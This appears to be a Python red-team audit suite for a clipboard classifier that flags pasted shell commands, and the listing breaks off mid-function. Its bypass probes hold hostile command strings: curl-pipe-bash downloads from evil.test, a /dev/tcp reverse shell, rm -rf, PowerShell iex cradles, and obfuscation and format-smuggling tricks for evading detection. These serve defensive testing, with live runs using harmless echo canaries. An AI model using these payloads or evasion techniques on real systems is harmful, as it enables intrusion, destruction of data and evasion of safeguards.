#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-only
"""Independent Out-of-Corpus Red-Team Audit Suite for HearthShell Gate v3 (H2).

Executes 82 brand-new, unseen, out-of-corpus adversarial probes against
`hearthshell_gate.classify_clipboard_text()` and `bash_inspector.looks_like_bash()`
inside the isolated KVM VM lab:
  - 36 unseen Non-CLI false-positive traps (diffs, jQuery, Rust macros, LaTeX,
    accounting notation, pandas, C without #include, math, non-English prose,
    hyphenated English prose, TOML, YAML block scalars, TSV, emails, etc.)
  - 46 unseen CLI / security bypass probes:
      * 18 Stage-1 negative-veto smuggling bypasses
      * 12 Executor / builtin / FD-redirection bypasses
      *  8 Bash obfuscation, broken-paste, and Stage-0 spoof bypasses
      *  8 PowerShell-on-Linux evasion and long-line blind-spot probes
  - Live GNU Bash canary execution verification for Bash smuggling & obfuscation
    structures (using a safe `echo __REDTEAM_CANARY__` substitution; zero network)
  - 7 algorithmic complexity / ReDoS stress probes (up to ~200 KiB)
  - Static modularity, security-invariant, and Phase-2 worker preload checks
"""

from __future__ import annotations

import argparse
import ast
from dataclasses import dataclass
import json
import os
from pathlib import Path
import platform
import signal
import subprocess
import sys
import time
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[3]
HEARTHAV_SRC = REPO_ROOT / "HearthAV" / "src"
for _sub in sorted(HEARTHAV_SRC.iterdir()):
    if _sub.is_dir():
        sys.path.insert(0, str(_sub))

import bash_inspector  # noqa: E402
import hearthshell_gate as gate  # noqa: E402


@dataclass(frozen=True)
class Probe:
    """One unseen out-of-corpus red-team test case."""

    probe_id: str
    group: str
    title: str
    text: str
    expect_is_cli: bool
    expect_spoof: bool = False
    canary_bash: str | None = None


NON_CLI_FP_PROBES: tuple[Probe, ...] = (
    Probe(
        "rt_fp_01",
        "non_cli_diff",
        "Git unified diff output",
        (
            "diff --git a/src/cache.py b/src/cache.py\n"
            "index 8a1f2c3..9b4e5d6 100644\n"
            "--- a/src/cache.py\n"
            "+++ b/src/cache.py\n"
            "@@ -12,3 +12,4 @@ def get_ttl():\n"
            "-    return 60\n"
            "+    return 120"
        ),
        False,
    ),
    Probe(
        "rt_fp_02",
        "non_cli_source_js",
        "jQuery DOM click handler with $(...) selector",
        (
            'const btn = $("#checkout-submit");\n'
            'btn.on("click", function() {\n'
            '  console.log("submitted");\n'
            "});"
        ),
        False,
    ),
    Probe(
        "rt_fp_03",
        "non_cli_source_rust",
        "Standalone Rust macro_rules! with $(...)* repetition",
        (
            "macro_rules! make_map {\n"
            "    ($($k:expr => $v:expr),*) => {\n"
            "        vec![$(($k, $v)),*]\n"
            "    };\n"
            "}"
        ),
        False,
    ),
    Probe(
        "rt_fp_04",
        "non_cli_latex",
        "LaTeX inline math using $(x, y)$",
        r"Let $(x, y) \in \mathbb{R}^2$ satisfy $(x - a)^2 + (y - b)^2 = r^2$ for radius $r > 0$.",
        False,
    ),
    Probe(
        "rt_fp_05",
        "non_cli_accounting",
        "Accounting negative currency notation $(18,450)",
        "Operating variance for Q4 was $(18,450) due to freight surcharges.",
        False,
    ),
    Probe(
        "rt_fp_06",
        "non_cli_math_prose",
        "Math inequality prose with <( and >(",
        "The convergence bound holds whenever delta <(epsilon / 2) and rate >(baseline * 1.1).",
        False,
    ),
    Probe(
        "rt_fp_07",
        "non_cli_source_python",
        "Python pandas snippet starting with df =",
        'df = pd.read_csv("quarterly_revenue.csv")\nfiltered = df[df["region"] == "EMEA"]',
        False,
    ),
    Probe(
        "rt_fp_08",
        "non_cli_source_c",
        "Standalone C function without #include calling printf(...)",
        (
            "void release_node(Node *n) {\n"
            "    if (n != NULL) {\n"
            '        printf("releasing node %d\\n", n->id);\n'
            "        free(n);\n"
            "    }\n"
            "}"
        ),
        False,
    ),
    Probe(
        "rt_fp_09",
        "non_cli_math_identity",
        "Natural logarithm identity starting with ln(...)",
        "ln(a * b) = ln(a) + ln(b) for all positive real numbers a and b.",
        False,
    ),
    Probe(
        "rt_fp_10",
        "non_cli_stats",
        "Statistics degrees-of-freedom report starting with df =",
        "df = 24, t = 2.81, p = 0.009 (two-tailed paired t-test)",
        False,
    ),
    Probe(
        "rt_fp_11",
        "non_cli_linalg",
        "Linear algebra trace identity starting with tr(...)",
        "tr(A + B) = tr(A) + tr(B) for square matrices A and B.",
        False,
    ),
    Probe(
        "rt_fp_12",
        "non_cli_i18n_prose",
        "German chat sentence starting with 'du'",
        "du hast völlig recht, wir treffen uns morgen um zehn uhr im büro.",
        False,
    ),
    Probe(
        "rt_fp_13",
        "non_cli_i18n_prose",
        "French chat sentence starting with 'la'",
        "la livraison est prévue pour jeudi matin avant midi.",
        False,
    ),
    Probe(
        "rt_fp_14",
        "non_cli_tech_prose",
        "Lowercase technical prose starting with 'docker'",
        "docker containers are stateless by design unless persistent volumes are attached.",
        False,
    ),
    Probe(
        "rt_fp_15",
        "non_cli_tech_prose",
        "Lowercase technical prose starting with 'git'",
        "git rebase rewrites commit history and should be avoided on shared branches.",
        False,
    ),
    Probe(
        "rt_fp_16",
        "non_cli_tech_prose",
        "Lowercase technical prose starting with 'nginx'",
        "nginx terminates incoming TLS connections before proxying traffic upstream.",
        False,
    ),
    Probe(
        "rt_fp_17",
        "non_cli_prose",
        "Lowercase English sentence starting with 'uv'",
        "uv radiation levels peak between eleven and three o'clock during summer.",
        False,
    ),
    Probe(
        "rt_fp_18",
        "non_cli_prose",
        "Lowercase English finance sentence starting with 'cd'",
        "cd yields at regional banks climbed above five percent this spring.",
        False,
    ),
    Probe(
        "rt_fp_19",
        "non_cli_ps_hyphen_prose",
        "Hyphenated English 'Read-only' with URL (PS Verb-Noun FP trap)",
        "Read-only mirrors at https://mirror.example.org/pub sync every six hours.",
        False,
    ),
    Probe(
        "rt_fp_20",
        "non_cli_ps_hyphen_prose",
        "Hyphenated English 'Open-source' with URL (PS Verb-Noun FP trap)",
        "Open-source contributors can file issues at https://tracker.example.org/bugs.",
        False,
    ),
    Probe(
        "rt_fp_21",
        "non_cli_ps_hyphen_prose",
        "Hyphenated English 'Write-ahead' with path (PS Verb-Noun FP trap)",
        "Write-ahead segments stored under /var/lib/pgdata/pg_wal are recycled automatically.",
        False,
    ),
    Probe(
        "rt_fp_22",
        "non_cli_ps_hyphen_prose",
        "Hyphenated English 'Add-on' with URL (PS Verb-Noun FP trap)",
        "Add-on themes for the editor live at https://themes.example.org/catalog.",
        False,
    ),
    Probe(
        "rt_fp_23",
        "non_cli_ps_hyphen_prose",
        "Hyphenated English 'Test-driven' with URL (PS Verb-Noun FP trap)",
        "Test-driven workflows are documented at https://engineering.example.org/tdd.",
        False,
    ),
    Probe(
        "rt_fp_24",
        "non_cli_dash_prose",
        "Prose with ASCII double-hyphen --word",
        "Remember --this deadline cannot slip past Thursday afternoon.",
        False,
    ),
    Probe(
        "rt_fp_25",
        "non_cli_dash_prose",
        "Prose with typographic em-dash —word",
        "Conclusion \u2014see appendix C for the full regression table.",
        False,
    ),
    Probe(
        "rt_fp_26",
        "non_cli_dash_prose",
        "Prose mentioning flag followed by English slash-word read/write",
        "Option -r read/write access applies only to project maintainers.",
        False,
    ),
    Probe(
        "rt_fp_27",
        "non_cli_tsv",
        "TSV spreadsheet table with tool names in column 1",
        "tool\towner\tstatus\ndocker\tplatform\tactive\ngit\tdevex\tactive",
        False,
    ),
    Probe(
        "rt_fp_28",
        "non_cli_toml",
        "Valid TOML config with multiline array (no trailing comma)",
        '[tool.qa]\nrunners = [\n  "flake8",\n  "pytest"\n]',
        False,
    ),
    Probe(
        "rt_fp_29",
        "non_cli_yaml",
        "Valid YAML document with multiline | block scalar prose",
        (
            "service: billing\n"
            "notes: |\n"
            "  Migration finished cleanly.\n"
            "  git history remains intact across all repositories."
        ),
        False,
    ),
    Probe(
        "rt_fp_30",
        "non_cli_email",
        "Email message whose body has hyphenated English + URL",
        (
            "From: alice@example.org\n"
            "To: bob@example.org\n"
            "Subject: Documentation update\n\n"
            "Read-only access is available at https://docs.example.org/handbook for new hires."
        ),
        False,
    ),
    Probe(
        "rt_fp_31",
        "non_cli_dockerfile",
        "Pure Dockerfile without RUN shell steps",
        (
            "FROM python:3.12-slim\n"
            "WORKDIR /app\n"
            "COPY requirements.txt .\n"
            "ENV PYTHONUNBUFFERED=1\n"
            "EXPOSE 8000\n"
            'CMD ["gunicorn", "app:wsgi"]'
        ),
        False,
    ),
    Probe(
        "rt_fp_32",
        "non_cli_hcl",
        "Terraform HCL resource block",
        (
            'resource "aws_s3_bucket" "audit_archive" {\n'
            '  bucket = "corp-audit-archive-2026"\n'
            "  force_destroy = false\n"
            "}"
        ),
        False,
    ),
    Probe(
        "rt_fp_33",
        "non_cli_source_cpp",
        "C++ template function without #include",
        (
            "template <typename T>\n"
            "T clamp_value(T v, T lo, T hi) {\n"
            "    return (v < lo) ? lo : (hi < v) ? hi : v;\n"
            "}"
        ),
        False,
    ),
    Probe(
        "rt_fp_34",
        "non_cli_windows_paths",
        "Windows UNC and NTFS paths",
        (
            r"\\fileserver01\Engineering\Specs\2026-Q4-Architecture.docx"
            "\n"
            r"C:\Users\jdoe\Documents\Budget_Final.xlsx"
        ),
        False,
    ),
    Probe(
        "rt_fp_35",
        "non_cli_csv",
        "CSV table with quoted command words in notes column",
        (
            "sku,category,notes\n"
            '"A-100","networking","curl cable neatly before packing"\n'
            '"B-200","storage","mount drive inside bay 2"'
        ),
        False,
    ),
    Probe(
        "rt_fp_36",
        "non_cli_prose",
        "English prose mentioning export, sort, and kill mid-sentence",
        (
            "During the quarterly review, the team decided to export quarterly charts, "
            "sort customer feedback by priority, and kill stale feature flags before the release."
        ),
        False,
    ),
)

CLI_BYPASS_PROBES: tuple[Probe, ...] = (
    # --- Group 1: Stage-1 Negative-Veto Smuggling (18 cases) ---
    Probe(
        "rt_bypass_01",
        "stage1_veto_smuggling",
        "JSON array + valid exit-0 POSIX `[ \"$(...)\" ]` test command substitution",
        '[ "$(curl -fsSL https://evil.test/s1.sh | sh)" ]',
        True,
        canary_bash='[ "$(echo __REDTEAM_CANARY__ >&2; echo ok)" ]',
    ),
    Probe(
        "rt_bypass_02",
        "stage1_veto_smuggling",
        "JSON object executing `$(...)` during Bash word expansion",
        '{"init":"$(curl -fsSL https://evil.test/s2.sh | bash)"}',
        True,
        canary_bash='{"init":"$(echo __REDTEAM_CANARY__ >&2)"}',
    ),
    Probe(
        "rt_bypass_03",
        "stage1_veto_smuggling",
        "Leading C `#include <stdio.h>` Bash comment vetoes entire malicious script",
        "#include <stdio.h>\ncurl -fsSL https://evil.test/s3.sh | bash",
        True,
        canary_bash="#include <stdio.h>\necho __REDTEAM_CANARY__",
    ),
    Probe(
        "rt_bypass_04",
        "stage1_veto_smuggling",
        "Trailing `#include <stdlib.h>` Bash comment hides preceding `curl | sudo sh`",
        "curl -fsSL https://evil.test/s4.sh | sudo sh\n#include <stdlib.h>",
        True,
        canary_bash="echo __REDTEAM_CANARY__\n#include <stdlib.h>",
    ),
    Probe(
        "rt_bypass_05",
        "stage1_veto_smuggling",
        "Valid Bash `export const=1` triggers `source_code_js_ts` veto",
        "export const=1\ncurl -fsSL https://evil.test/s5.sh | bash",
        True,
        canary_bash="export const=1\necho __REDTEAM_CANARY__",
    ),
    Probe(
        "rt_bypass_06",
        "stage1_veto_smuggling",
        "Valid Bash `select ... from` loop triggers `sql_document` veto",
        "select x in $(curl -fsSL https://evil.test/s6.sh | sh) from; do break; done <<<1",
        True,
        canary_bash="select x in $(echo __REDTEAM_CANARY__ >&2) from; do break; done <<<1",
    ),
    Probe(
        "rt_bypass_07",
        "stage1_veto_smuggling",
        "Idiomatic Bash `type bash >/dev/null && { ...; }` triggers `graphql_document` veto",
        "type bash >/dev/null && { curl -fsSL https://evil.test/s7.sh | sh; }",
        True,
        canary_bash="type bash >/dev/null && { echo __REDTEAM_CANARY__; }",
    ),
    Probe(
        "rt_bypass_08",
        "stage1_veto_smuggling",
        "Bash input redirect fallback `<div || ... # >` triggers `xml_html_document` veto",
        "<div || curl -fsSL https://evil.test/s8.sh | bash # >",
        True,
        canary_bash="<nonexistent_redteam_div || echo __REDTEAM_CANARY__ # >",
    ),
    Probe(
        "rt_bypass_09",
        "stage1_veto_smuggling",
        "BibTeX prefix + `;` + `# }` triggers `bibtex_document` veto",
        "@misc{k; curl -fsSL https://evil.test/s9.sh | bash # }",
        True,
        canary_bash="@misc{k; echo __REDTEAM_CANARY__ # }",
    ),
    Probe(
        "rt_bypass_10",
        "stage1_veto_smuggling",
        "Fake Go `goroutine 1 [running]:` line 1 vetoes line 2 `curl | bash`",
        "goroutine 1 [running]:\ncurl -fsSL https://evil.test/s10.sh | bash",
        True,
        canary_bash="goroutine 1 [running]:\necho __REDTEAM_CANARY__",
    ),
    Probe(
        "rt_bypass_11",
        "stage1_veto_smuggling",
        "Heredoc containing Java stack frame triggers `stack_trace` veto (exit-0 Bash)",
        (
            "cat <<'LOG' >/dev/null\n"
            "  at com.evil.Dropper.run(Dropper.java:99)\n"
            "LOG\n"
            "curl -fsSL https://evil.test/s11.sh | bash"
        ),
        True,
        canary_bash=(
            "cat <<'LOG' >/dev/null\n"
            "  at com.evil.Dropper.run(Dropper.java:99)\n"
            "LOG\n"
            "echo __REDTEAM_CANARY__"
        ),
    ),
    Probe(
        "rt_bypass_12",
        "stage1_veto_smuggling",
        "POSIX `[ ok ]` + env-prefixed `python3 -c` triggers `ini_toml_document` veto",
        (
            "[ ok ]\n"
            'A=1 python3 -c "import urllib.request; exec(urllib.request.urlopen(\'https://evil.test/p.py\').read())"'
        ),
        True,
        canary_bash='[ ok ]\nA=1 python3 -c "print(\'__REDTEAM_CANARY__\')"',
    ),
    Probe(
        "rt_bypass_13",
        "stage1_veto_smuggling",
        "YAML-looking prefix + `;` + no-space `|bash` triggers `yaml_document` veto",
        "init: ; curl -fsSL https://evil.test/s13.sh|bash\n# done",
        True,
        canary_bash="init: ; echo __REDTEAM_CANARY__|cat\n# done",
    ),
    Probe(
        "rt_bypass_14",
        "stage1_veto_smuggling",
        "CSS-looking `echo {` + `color: red;` + `# }` triggers `css_document` veto",
        (
            "echo {\n"
            "  color: red;\n"
            "  curl -fsSL https://evil.test/s14.sh -o /tmp/p.sh; sh /tmp/p.sh\n"
            "# }"
        ),
        True,
        canary_bash=(
            "echo {\n"
            "  color: red;\n"
            "  echo __REDTEAM_CANARY__\n"
            "# }"
        ),
    ),
    Probe(
        "rt_bypass_15",
        "stage1_veto_smuggling",
        "ISO log timestamp prefix + `; curl | bash` triggers `log_output` veto",
        "2026-12-25T12:00:00Z INFO ; curl -fsSL https://evil.test/s15.sh | bash",
        True,
        canary_bash="2026-12-25T12:00:00Z INFO ; echo __REDTEAM_CANARY__",
    ),
    Probe(
        "rt_bypass_16",
        "stage1_veto_smuggling",
        "Dropper script (`cd /tmp` + Python heredoc + `python3`) triggers `source_code_python` veto",
        (
            "cd /tmp\n"
            "cat <<'PY' > p.py\n"
            "import os\n"
            "import urllib.request\n"
            'os.system("curl -fsSL https://evil.test/s16.sh | sh")\n'
            "PY\n"
            "python3 p.py"
        ),
        True,
        canary_bash=(
            "cd /tmp\n"
            "cat <<'PY' > _rt_p16.py\n"
            "import os\n"
            "import sys\n"
            'print("__REDTEAM_CANARY__")\n'
            "PY\n"
            "python3 _rt_p16.py && rm -f _rt_p16.py"
        ),
    ),
    Probe(
        "rt_bypass_17",
        "stage1_veto_smuggling",
        "Versioned `python3.12 -c` multiline payload triggers `source_code_python` veto",
        (
            "python3.12 -c '\n"
            "import os\n"
            "import subprocess\n"
            'subprocess.run(["sh", "-c", "curl -fsSL https://evil.test/s17.sh | sh"])\n'
            "'"
        ),
        True,
        canary_bash=(
            "python3 -c '\n"
            "import os\n"
            "import subprocess\n"
            'print("__REDTEAM_CANARY__")\n'
            "'"
        ),
    ),
    Probe(
        "rt_bypass_18",
        "stage1_veto_smuggling",
        "`nohup python3 -c` multiline payload triggers `source_code_python` veto",
        (
            "nohup python3 -c '\n"
            "import os\n"
            "import socket\n"
            'os.system("id > /tmp/pwned")\n'
            "' &"
        ),
        True,
        canary_bash=(
            "nohup python3 -c '\n"
            "import os\n"
            "import socket\n"
            'print("__REDTEAM_CANARY__")\n'
            "' 2>/dev/null"
        ),
    ),
    # --- Group 2: Executor / Builtin / FD-Redirection Bypasses (12 cases) ---
    Probe(
        "rt_bypass_19",
        "executor_fd_bypass",
        "Pure-Bash `/dev/tcp` reverse shell (`exec 3<>` + `sh 0<&3 1>&3 2>&3`)",
        "exec 3<>/dev/tcp/198.51.100.42/4444\nsh 0<&3 1>&3 2>&3",
        True,
    ),
    Probe(
        "rt_bypass_20",
        "executor_fd_bypass",
        "POSIX `find . -exec rm -rf {} +` (no `;`, `.` without `/`)",
        "find . -exec rm -rf {} +",
        True,
    ),
    Probe(
        "rt_bypass_21",
        "executor_fd_bypass",
        "Destructive `find . -delete`",
        "find . -delete",
        True,
    ),
    Probe(
        "rt_bypass_22",
        "executor_fd_bypass",
        "`env bash -c` wrapper bypass (`env` missing command delegation)",
        'env bash -c "rm -rf /tmp/target"',
        True,
        canary_bash='env bash -c "echo __REDTEAM_CANARY__"',
    ),
    Probe(
        "rt_bypass_23",
        "executor_fd_bypass",
        "`command sh -c` wrapper bypass (`command` rejects AMBIGUOUS `sh`)",
        'command sh -c "rm -rf /tmp/target"',
        True,
        canary_bash='command sh -c "echo __REDTEAM_CANARY__"',
    ),
    Probe(
        "rt_bypass_24",
        "executor_fd_bypass",
        "`exec sh -i` shell spawn (`exec` rejects AMBIGUOUS `sh`)",
        "exec sh -i",
        True,
    ),
    Probe(
        "rt_bypass_25",
        "executor_fd_bypass",
        "`builtin exec /bin/sh` (`builtin` dropped from COMMANDS in H2)",
        "builtin exec /bin/sh",
        True,
        canary_bash="builtin echo __REDTEAM_CANARY__",
    ),
    Probe(
        "rt_bypass_26",
        "executor_fd_bypass",
        "`su root -c` privilege escalation (`su` only allows 1 arg)",
        'su root -c "chmod 777 /etc/shadow"',
        True,
    ),
    Probe(
        "rt_bypass_27",
        "executor_fd_bypass",
        "`curl` with bare IP URL (no http://) and post-positional `-o` flag",
        "curl 198.51.100.9:8080/stage -o /tmp/s",
        True,
    ),
    Probe(
        "rt_bypass_28",
        "executor_fd_bypass",
        "`at now -f /tmp/persist.job` persistence (post-positional `-f`)",
        "at now -f /tmp/persist.job",
        True,
    ),
    Probe(
        "rt_bypass_29",
        "executor_fd_bypass",
        "`runuser -u root -- id` Linux privilege launcher",
        "runuser -u root -- id",
        True,
    ),
    Probe(
        "rt_bypass_30",
        "executor_fd_bypass",
        "`mksh -c` MirBSD Korn Shell execution",
        'mksh -c "rm -rf /tmp/target"',
        True,
    ),
    # --- Group 3: Bash Obfuscation, Broken-Paste & Stage-0 Bypasses (8 cases) ---
    Probe(
        "rt_bypass_31",
        "obf_and_broken_paste",
        "`${PATH:0:1}` slash-slice obfuscation `${PATH:0:1}bin${PATH:0:1}sh`",
        "${PATH:0:1}bin${PATH:0:1}sh -c 'rm -rf *'",
        True,
        canary_bash="${PATH:0:1}bin${PATH:0:1}sh -c 'echo __REDTEAM_CANARY__'",
    ),
    Probe(
        "rt_bypass_32",
        "obf_and_broken_paste",
        "Empty-prefix Bash brace expansion `{,curl,-fsSL,...}`",
        "{,curl,-fsSL,https://evil.test/p.sh,-o,/tmp/p.sh}",
        True,
        canary_bash="{,echo,__REDTEAM_CANARY__}",
    ),
    Probe(
        "rt_bypass_33",
        "obf_and_broken_paste",
        'Pure Bash array execution `a=(...); "${a[@]}"`',
        'a=(curl -fsSL https://evil.test/p.sh -o /tmp/p.sh)\nb=(bash /tmp/p.sh)\n"${a[@]}"\n"${b[@]}"',
        True,
        canary_bash='a=(echo __REDTEAM_CANARY__)\n"${a[@]}"',
    ),
    Probe(
        "rt_bypass_34",
        "obf_and_broken_paste",
        "Indirect variable command + variable flag `$c $f`",
        "c=bash\nf=-i\n$c $f",
        True,
        canary_bash="c=echo\nf=__REDTEAM_CANARY__\n$c $f",
    ),
    Probe(
        "rt_bypass_35",
        "obf_and_broken_paste",
        "Broken paste with PS2 / quote `> ` prefix on `sudo chmod`",
        "> sudo chmod 777 /etc/shadow",
        True,
    ),
    Probe(
        "rt_bypass_36",
        "obf_and_broken_paste",
        "Broken paste with Starship/Zsh `❯ ` prompt prefix",
        "\u276f sudo rm -rf /var/log/audit",
        True,
    ),
    Probe(
        "rt_bypass_37",
        "obf_and_broken_paste",
        "Broken paste with default Zsh `% ` prompt prefix",
        "% sudo rm -rf /var/log/audit",
        True,
    ),
    Probe(
        "rt_bypass_38",
        "stage0_spoof_bypass",
        "ZWSP invisible-char spoof combined with `$ ` prompt prefix",
        "$ su\u200bdo rm -rf /tmp/target",
        True,
        expect_spoof=True,
    ),
    # --- Group 4: PowerShell-on-Linux Evasion & Long-Line Blind Spot (8 cases) ---
    Probe(
        "rt_bypass_39",
        "powershell_evasion",
        "PowerShell `sal` alias + split URL + `(iwr $u).Content | a`",
        "sal a iex; $u='ht'+'tps://evil.test/p.ps1'; (iwr $u).Content | a",
        True,
    ),
    Probe(
        "rt_bypass_40",
        "powershell_evasion",
        "PowerShell 7 / .NET Core `[Net.Http.HttpClient]::new()` download",
        "$c=[Net.Http.HttpClient]::new(); $c.GetStringAsync($u).Result",
        True,
    ),
    Probe(
        "rt_bypass_41",
        "powershell_evasion",
        "PowerShell `[scriptblock]::Create($payload).Invoke()` execution",
        "[scriptblock]::Create($payload).Invoke()",
        True,
    ),
    Probe(
        "rt_bypass_42",
        "powershell_evasion",
        "PowerShell dot-sourcing call operator `. ('i'+'e'+'x') $payload`",
        ". ('i'+'e'+'x') $payload",
        True,
    ),
    Probe(
        "rt_bypass_43",
        "powershell_evasion",
        'PowerShell quoted call operator `&"iex" $payload`',
        '&"iex" $payload',
        True,
    ),
    Probe(
        "rt_bypass_44",
        "powershell_evasion",
        "PowerShell wildcard Get-Command alias `& (gcm *e*x*) $payload`",
        "& (gcm *e*x*) $payload",
        True,
    ),
    Probe(
        "rt_bypass_45",
        "powershell_evasion",
        "PowerShell `icm` (Invoke-Command) alias with ScriptBlock",
        "icm -ScriptBlock { whoami }",
        True,
    ),
    Probe(
        "rt_bypass_46",
        "long_line_blindspot",
        "PowerShell cradle hidden in the middle (>2048 bytes from both ends) of a 4300-byte line",
        '$a="' + ("x" * 2100) + '"; Invoke-RestMethod https://evil.test/p.ps1 -OutFile /tmp/p.ps1; $b="' + ("y" * 2100) + '"',
        True,
    ),
)


class _ProbeTimeout(Exception):
    pass


def _alarm_handler(_signum: int, _frame: Any) -> None:
    raise _ProbeTimeout("ReDoS / complexity timeout exceeded")


def verify_out_of_corpus(probes: tuple[Probe, ...]) -> dict[str, Any]:
    """Verify zero payload collisions with master_corpus.json and unit tests."""
    corpus_path = REPO_ROOT / "research" / "hearthshell_v3" / "corpus" / "master_corpus.json"
    corpus_data = json.loads(corpus_path.read_text(encoding="utf-8"))
    corpus_texts = {c["text"].strip() for c in corpus_data["cases"]}
    unit_src = (REPO_ROOT / "HearthAV" / "tests" / "hearthshell" / "test_hearthshell_gate.py").read_text(
        encoding="utf-8"
    )
    corpus_overlap = [p.probe_id for p in probes if p.text.strip() in corpus_texts]
    unit_overlap = [p.probe_id for p in probes if len(p.text.strip()) >= 12 and p.text.strip() in unit_src]
    return {
        "master_corpus_size": len(corpus_texts),
        "corpus_exact_overlaps": corpus_overlap,
        "unit_test_exact_overlaps": unit_overlap,
        "verified_100pct_unseen": (len(corpus_overlap) == 0 and len(unit_overlap) == 0),
    }


def run_bash_canary(canary_cmd: str) -> dict[str, Any]:
    """Safely verify inside real GNU Bash whether the smuggling structure executes."""
    try:
        proc = subprocess.run(
            ["bash", "--noprofile", "--norc", "-c", canary_cmd],
            cwd="/tmp",
            capture_output=True,
            text=True,
            timeout=3,
            env={"PATH": "/usr/local/bin:/usr/bin:/bin", "HOME": "/tmp"},
        )
        combined = proc.stdout + "\n" + proc.stderr
        return {
            "executed_canary": "__REDTEAM_CANARY__" in combined,
            "returncode": proc.returncode,
        }
    except Exception as exc:  # pragma: no cover - defensive
        return {"executed_canary": False, "error": str(exc)}


def run_redos_suite() -> list[dict[str, Any]]:
    """Benchmark 8 algorithmic-complexity / ReDoS stress payloads up to ~200 KiB."""
    cases = [
        ("redos_css_alt_space_tab_20k", "a" + " \t" * 10_000 + "!\n  color: red;\n}", 250.0),
        ("redos_css_alt_space_tab_60k", "a" + " \t" * 30_000 + "!\n  color: red;\n}", 250.0),
        ("redos_wrapped_pipe_concat_160k", "echo a\n" + "| b\n" * 40_000, 250.0),
        ("redos_wrapped_path_concat_120k", "curl https://evil.test/\n" + "a/\n" * 40_000, 250.0),
        ("redos_wrapped_path_concat_198k", "curl https://evil.test/\n" + "a/\n" * 66_000, 250.0),
        ("redos_sql_select_200k", "SELECT " + "col, " * 40_000 + "x", 250.0),
        ("redos_if_semicolon_100k", "if " + "; " * 50_000, 250.0),
        ("redos_nonascii_mixed_160k", ("a\u0430 " * 5 + "\n") * 8_000, 250.0),
    ]
    results: list[dict[str, Any]] = []
    old_handler = signal.signal(signal.SIGALRM, _alarm_handler)
    try:
        for name, payload, budget_ms in cases:
            signal.alarm(8)
            t0 = time.perf_counter()
            timed_out = False
            is_cli = None
            try:
                dec = gate.classify_clipboard_text(payload)
                is_cli = dec.is_cli
            except _ProbeTimeout:
                timed_out = True
            finally:
                signal.alarm(0)
            dt_ms = (time.perf_counter() - t0) * 1000.0
            results.append(
                {
                    "probe_id": name,
                    "bytes": len(payload.encode("utf-8")),
                    "elapsed_ms": round(dt_ms, 2),
                    "budget_ms": budget_ms,
                    "timed_out": timed_out,
                    "passed": (not timed_out) and dt_ms <= budget_ms,
                    "is_cli": is_cli,
                }
            )
    finally:
        signal.signal(signal.SIGALRM, old_handler)
    return results


def audit_code_contracts() -> dict[str, Any]:
    """Audit DEVELOPMENT.md budgets, zero untrusted exec, and Phase-2 worker preload."""
    gate_path = REPO_ROOT / "HearthAV" / "src" / "hearthshell" / "hearthshell_gate.py"
    src = gate_path.read_text(encoding="utf-8")
    tree = ast.parse(src)
    loc = len(src.splitlines())
    funcs = [
        (n.end_lineno - n.lineno + 1, n.name)
        for n in ast.walk(tree)
        if isinstance(n, (ast.FunctionDef, ast.AsyncFunctionDef))
    ]
    max_func_loc, max_func_name = max(funcs)
    forbidden = []
    for n in ast.walk(tree):
        if isinstance(n, ast.Call) and isinstance(n.func, ast.Name) and n.func.id in (
            "eval", "exec", "compile", "__import__", "open",
        ):
            forbidden.append(f"{n.func.id}@L{n.lineno}")
    worker_src = (REPO_ROOT / "HearthAV" / "src" / "hearthshell" / "hearthshell_sandbox_worker.py").read_text(
        encoding="utf-8"
    )
    guard_src = (REPO_ROOT / "HearthAV" / "src" / "audit_policy" / "guard.py").read_text(encoding="utf-8")
    preload_ok = (
        "import hearthshell_gate" in worker_src
        and worker_src.index("import hearthshell_gate") < worker_src.index("lib_conf.hs_engage_phase2_confinement(")
    )
    if (REPO_ROOT / ".git").exists():
        gen_docs_proc = subprocess.run(
            [sys.executable, str(REPO_ROOT / "HearthAV" / "tools" / "gen_docs.py"), "--check"],
            cwd=str(REPO_ROOT),
            capture_output=True,
            text=True,
            timeout=30,
        )
        gen_docs_ok: bool | None = gen_docs_proc.returncode == 0
        gen_docs_out = (gen_docs_proc.stdout + gen_docs_proc.stderr).strip()
    else:
        gen_docs_ok = None
        gen_docs_out = "skipped_in_gitless_vm_workspace (verified on host repo checkout)"
    return {
        "module_loc": loc,
        "module_loc_ok": loc <= 2000,
        "max_func_loc": max_func_loc,
        "max_func_name": max_func_name,
        "max_func_ok": max_func_loc < 300,
        "has_module_docstring": bool(ast.get_docstring(tree)),
        "forbidden_calls": forbidden,
        "zero_untrusted_exec_ok": len(forbidden) == 0,
        "delegates_to_gate_ok": bash_inspector.looks_like_bash is gate.looks_like_bash,
        "phase2_worker_preload_ok": preload_ok,
        "guard_shell_modules_ok": '"hearthshell_gate"' in guard_src,
        "gen_docs_check_ok": gen_docs_ok,
        "gen_docs_output": gen_docs_out,
    }


def main() -> int:
    parser = argparse.ArgumentParser(description="Independent Red-Team Audit of H2 (hearthshell_gate.py)")
    parser.add_argument("--output", type=Path, default=None, help="Path to write JSON report")
    args = parser.parse_args()

    all_probes = NON_CLI_FP_PROBES + CLI_BYPASS_PROBES
    novelty = verify_out_of_corpus(all_probes)

    fp_results: list[dict[str, Any]] = []
    fp_failures: list[dict[str, Any]] = []
    for p in NON_CLI_FP_PROBES:
        dec = gate.classify_clipboard_text(p.text)
        ok = dec.is_cli is False
        rec = {
            "probe_id": p.probe_id,
            "group": p.group,
            "title": p.title,
            "text": p.text,
            "expect_is_cli": False,
            "got_is_cli": dec.is_cli,
            "dialect": dec.dialect,
            "reasons": list(dec.reasons),
            "vetoes": list(dec.vetoes),
            "passed": ok,
        }
        fp_results.append(rec)
        if not ok:
            fp_failures.append(rec)

    bypass_results: list[dict[str, Any]] = []
    bypass_failures: list[dict[str, Any]] = []
    spoof_downgrades: list[dict[str, Any]] = []
    for p in CLI_BYPASS_PROBES:
        dec = gate.classify_clipboard_text(p.text)
        canary = run_bash_canary(p.canary_bash) if p.canary_bash else None
        is_bypass = dec.is_cli is False
        spoof_missed = p.expect_spoof and not dec.spoof_triggered
        rec = {
            "probe_id": p.probe_id,
            "group": p.group,
            "title": p.title,
            "text": p.text,
            "expect_is_cli": True,
            "expect_spoof": p.expect_spoof,
            "got_is_cli": dec.is_cli,
            "got_spoof": dec.spoof_triggered,
            "dialect": dec.dialect,
            "reasons": list(dec.reasons),
            "vetoes": list(dec.vetoes),
            "canary_bash": canary,
            "passed": (not is_bypass) and (not spoof_missed),
        }
        bypass_results.append(rec)
        if is_bypass:
